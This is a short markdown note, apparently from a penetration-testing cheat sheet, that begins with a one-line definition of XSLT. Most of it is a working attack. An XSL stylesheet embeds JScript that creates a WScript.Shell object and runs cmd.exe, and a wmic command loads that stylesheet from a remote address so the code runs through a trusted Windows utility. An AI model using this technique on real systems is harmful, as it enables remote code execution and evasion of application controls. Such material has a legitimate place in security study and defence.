# XSL - eXtensible Stylesheet Language

* XSLT
  * XSL Transformation to use XSL doc to transform an XML doc into a different format such as XHTML

```xml
<?xml version='1.0'?>
<stylesheet version="1.0" xmlns="http://www.w3.org/1999/XSL/Transform" xmlns:ms="urn:schemas-microsoft-com:xslt" xmlns:user="http://mycompany.com/mynamespace">
<output method="text"/>
    <ms:script implements-prefix="user" language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell");
            r.Run("cmd.exe");
    ]]> </ms:script>
</stylesheet>
```

```bash
C:\>wmic process get brief /format:"http://192.168.0.74/test.xsl"
```
